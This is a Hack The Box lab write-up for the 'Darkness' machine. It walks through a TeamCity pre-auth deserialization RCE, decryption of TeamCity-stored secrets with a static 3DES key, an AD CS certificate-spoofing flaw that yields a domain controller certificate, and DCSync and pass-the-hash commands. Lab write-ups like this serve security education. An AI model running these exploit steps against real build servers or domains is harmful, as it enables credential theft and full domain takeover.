# HTB Darkness: when the build server holds the keys to the domain

Machine: Darkness (HTB, Easy)
Domain: `DARKNESS.HTB` / DC01
Target: `10.129.94.33`
Date: 19 Dec 2026

*Flags are left out of this writeup because the box was still active when I wrote it. Everything else is reproducible from the steps below.*

## The short version

A domain controller with a static marketing site on port 80. IIS reverse-proxies a hidden TeamCity instance behind a host header. TeamCity is vulnerable to CVE-2026-63077 (pre-auth RCE through the agent polling protocol), which gets a shell as `svc_teamcity`. A VCS root in TeamCity holds a scrambled password that decrypts to a domain user, `l.dustiness`. That user has no path to Domain Admin on paper, but an AD CS bug (CVE-2026-54121, "Certighost") lets a low-privileged user get a certificate for `DC01$`. From there it's PKINIT as the domain controller, DCSync, and flags.

Nothing exotic in the tooling. The annoying parts were versions and clocks, which I'll cover because they cost me more time than the exploit.

## Recon

Full TCP scan:

```
nmap -Pn -sT --min-rate 2000 -p- -T4 10.129.94.33
```

Open ports: 53, 80, 88, 135, 139, 389, 445, 464, 593, 636, 3268, 3269, 5985, 9389, and the usual pile of dynamic RPC. Classic DC footprint.

Service/version scan and LDAP rootDSE:

```
nmap -Pn -sT -sV -p 53,80,88,135,139,389,445,464,593,636,3268,3269,5985,9389 \
  --script smb-os-discovery,http-title,http-headers,ldap-rootdse,ssl-cert,smb2-security-mode \
  10.129.94.33

ldapsearch -x -H ldap://10.129.94.33 -s base -b "" currentTime
```

Domain is `DARKNESS.HTB`, host `DC01`, Windows Server 2025 build 26100. Port 80 redirects to `http://darkness.htb/`. I added `10.129.94.33 darkness.htb` to `/etc/hosts` and looked at the page.

## The website is a dead end, which is the point

The site is a static landing page for "Darkness Security", some fictional infosec SaaS company. Almost no JavaScript, no forms, no API. Directory brute force with the usual lists found only `/aspnet_client`. The page copy mentions "Certificate Monitoring", "ADCS template auditing", "Purple Team Console". I noted it but honestly the marketing copy was there to tell you what the box is about.

Relevant human detail: the site quotes its founder, Lauren Dustiness. Keep that name in mind.

Anonymous LDAP only gives rootDSE, so no user list yet. SMB null sessions don't list shares. Time to look for virtual hosts.

`gobuster`/`ffuf` against the Host header with `dirb/common.txt` found nothing useful, which tracks: the vhost name is hyphenated. I only found `devops-portal.darkness.htb` after throwing a larger, more "internal tool" sounding list at it. That said, the box being an AD box, checking the `Host` header on the same IP for things like `devops-portal`, `teamcity`, `build`, `ci` is the first thing I'd try if I did it again.

```
curl -s -o /dev/null -w '%{http_code} %{size_download}\n' -H 'Host: devops-portal.darkness.htb' http://10.129.94.33/
# 401 67
```

A 401 with a `TeamCity` Basic realm and `X-Powered-By: ARR/3.0`. So IIS is reverse-proxying TeamCity at `/`, and the main site is just the default binding.

## TeamCity: CVE-2026-63077

I didn't know the CVE number at first, just that the response has a `TeamCity-Node-Id: MAIN_SERVER` header. The agent polling endpoints under `/app/agents/v1/` don't require auth, and the behaviour matches CVE-2026-63077. The bug:

1. `POST /app/agents/v1/register` with an `<agentDetails>` XML body returns a `TeamCity-AgentSessionId` for any made-up agent. No auth.
2. `POST /app/agents/v1/commands/error` with that session ID and a crafted XStream object graph deserializes attacker-controlled XML. The chain in the public exploit uses HSQLDB metadata storage plus FreeMarker's `HashAdapter` to write a `.jspws` file into the TeamCity webroot.
3. Request the `.jspws` path to execute commands and read the output.

Public tool: `araizcorp/CVE-2026-63077-HADES-TC`. The script expects a TeamCity URL and doesn't have a Host override option, so I patched the one place it builds `urllib.request.Request` to add `Host: devops-portal.darkness.htb` and pointed it at the IP.

Two gotchas that had nothing to do with the vuln:

- Clear `http_proxy`/`https_proxy` in WSL or urllib will sit on the proxy and time out.
- Raise the HTTP timeout. The `.jspws` write is not instant; the default 15s was occasionally too short.

```
python3 hades_tc_v2.py http://10.129.94.33 --http-timeout 90 --cmd "whoami"

[+] Registering session: /app/agents/v1/register returned session 3:a7b3b4d6...
[+] Triggering deserialization: /app/agents/v1/commands/error returned HTTP 500
[+] Triggering JSPWS payload: /05608e6a8a61.jspws returned HTTP 200
darkness\svc_teamcity
```

The 500 on the deserialization endpoint is normal. Don't treat it as a failure.

The script has a `--loot` option that pulls secrets out of TeamCity's config on disk, which saved me from writing my own command wrapper. The interesting file:

```
C:\ProgramData\JetBrains\TeamCity\config\projects\PlatformEngineering\vcsRoots\PlatformEngineering_InfraScripts.xml

<param name="secure:password" value="zxx..." />
<param name="url" value="https://dc01.darkness.htb/platform/infra-scripts.git" />
<param name="username" value="DARKNESS\l.dustiness" />
```

TeamCity keeps stored secrets as `zxx` + hex. The "encryption" is 3DES-ECB with a static key (`3d160b396e59ecff00636f883704f70a0b2d47a7159d3633`), which is well documented and implemented in the same repo (`decrypt_tc.py`). Decrypting the blob gives a short lowercase password, which I've replaced with `<password>` from here on.

So: `DARKNESS\l.dustiness : <password>`. Checked it over SMB with impacket before using it anywhere.

## l.dustiness and the odd WinRM result

`l.dustiness` is a normal domain user, member of `Remote Management Users`. The DC is not writable over SMB for this account. LDAP binds work but only over LDAPS; plain LDAP on 389 returns "Strong(er) authentication required" (the DC enforces signing), so use:

```
ldapsearch -x -H ldaps://10.129.94.33:636 -D l.dustiness@darkness.htb -w '<password>' \
  -b 'DC=DARKNESS,DC=HTB' '(objectClass=group)'
```

I tried WinRM on 5985 with these creds and got `Access denied` (WSMan fault 5) even though the user is in Remote Management Users. I never got to the bottom of it; possibly the account is restricted another way, or it was a pywinrm/NTLM quirk. Worth keeping in mind: not every group membership means a login works. It didn't matter in the end because the escalation doesn't need WinRM.

Groups worth noting: nothing privileged. The account exists to be "the user who can enroll". If I'd stopped at privilege enumeration I'd have concluded the box was over.

## Certighost (CVE-2026-54121)

The landing page advertised ADCS template auditing, so I pulled the CA and templates over LDAPS:

```
ldapsearch ... -b "CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration,DC=DARKNESS,DC=HTB" "(objectClass=pKICertificateTemplate)"
ldapsearch ... -b "CN=Enrollment Services,CN=Public Key Services,CN=Services,CN=Configuration,DC=DARKNESS,DC=HTB"
```

CA is `DARKNESS-CA` on the same host. Default templates are present, `Machine` included. With a standard template and nothing unusual in the ACLs there's nothing to ESC1-ESC8 from. The trick on this box is a 2026 ADCS bug called Certighost: when an enrollment request carries a `cdc` attribute, the CA follows it and resolves directory data from a host you supply. Point `cdc` at your own IP, run a fake LDAP/LSA responder, and when the CA follows the redirect to "verify" the target object, you feed it the object of `DC01$`. The CA then issues a certificate whose SAN is the DC's own DNS name, to your fake computer account. No template misconfiguration involved.

Public tool: `araizcorp/MORRIGAN-ADCS`, a single-file operator edition. The workflow: authenticate as the low-priv user, create a computer account (`GHOST...$`), start the rogue LDAP on 389 and SMB/Netlogon on 445, submit the request to the CA over ICPR, then PKINIT as `DC01$`.

Three things broke on the first attempts:

1. **Privileged ports.** It binds local 389 and 445, so run it under `sudo`. Free the ports first if you have leftovers: `sudo fuser -k 389/tcp 445/tcp`.
2. **Impacket version.** My distro impacket was 0.11, which doesn't have `smbserver.NetLogon`. The CA callback then fails and the request comes back as `0x800706ba / Denied by Policy Module`. That error message is a liar; it's a callback failure, not a policy decision. `pip3 install --user -U impacket` (got 0.13.1) and run with `PYTHONPATH` pointing to the user site fixed it. The script's `--debug` output even warns about this.
3. **Clock skew.** After fixing impacket the CA issued the cert, but PKINIT failed with `KRB_AP_ERR_SKEW`. My WSL clock was seven hours behind the DC. WSL doesn't always track time well when the host sleeps. Read the DC's time and set it:

```
ldapsearch -x -H ldap://10.129.94.33 -s base -b "" currentTime
sudo date -u -s "2026-12-19 02:35:08"   # whatever the DC says
```

After that:

```
sudo python3 morrigan_adcs.py -d darkness.htb -u l.dustiness -p '<password>' \
  --dc-ip 10.129.94.33 --listener 10.10.14.225 --yes --show-secrets

    DC: 10.129.94.33 | CA: DARKNESS-CA (10.129.94.33)
[*] Creating computer: GHOSTGOTDNRSH$
[*] Requesting certificate (template=Machine, cdc=10.10.14.225)
    Saved: /tmp/morr/dc01.pfx
[*] PKINIT as DC01$
[*] Credential material recovered for DC01$
    DC01$:...:<dc01_nt_hash>
```

A time sync and an impacket upgrade, after which the whole chain just ran. That is the part of these boxes I remember: not the exploit, the environment.

## DCSync and flags

`DC01$` can replicate, so DCSync the Administrator and then use the hash:

```
secretsdump.py -hashes ':dc01_nt_hash' -just-dc-user Administrator \
  -dc-ip 10.129.94.33 'DARKNESS/DC01$@10.129.94.33'

Administrator:500:aad3b435b51404eeaad3b435b51404ee:<admin_nt_hash>:::
```

Then read the flags over WMI, since WinRM wasn't cooperating:

```
wmiexec.py -hashes ':admin_nt_hash' -dc-ip 10.129.94.33 \
  'DARKNESS/Administrator@10.129.94.33' \
  'powershell -c "Get-ChildItem -Recurse C:\Users -Include user.txt,root.txt | % { $_.FullName; Get-Content $_.FullName }"'

C:\Users\l.dustiness\Desktop\user.txt
<user flag>
C:\Users\Administrator\Desktop\root.txt
<root flag>
```

## What I'd tell someone doing this box next

- First check for vhosts on the IIS IP. `devops-portal.darkness.htb` is the whole box. A hyphenated wordlist matters; plain `common.txt` misses it.
- If TeamCity answers, read the version and check the agent polling endpoints. `register` returning a session without auth is the giveaway.
- TeamCity `zxx` secrets are 3DES with a static key. If the VCS root only has a password, try it as a domain login before going deeper.
- For AD CS, dump templates *and* check the CA. When the CA returns `0x800706ba` on a weird request, suspect your callback stack, not the policy module. Check impacket's version.
- Kerberos errors are usually time errors. If WSL is your attack box, `date -u` vs the DC's `currentTime` should be step one of any PKINIT debugging.
- WinRM access denied for a user who is in Remote Management Users is a real thing here; `wmiexec` with a hash is the fallback.

Tools used: nmap, impacket (secretsdump, wmiexec), ldapsearch, HADES-TC, MORRIGAN-ADCS, TeamCity `decrypt_tc.py`.

---

*Writeup for educational use on the HTB lab machine.*
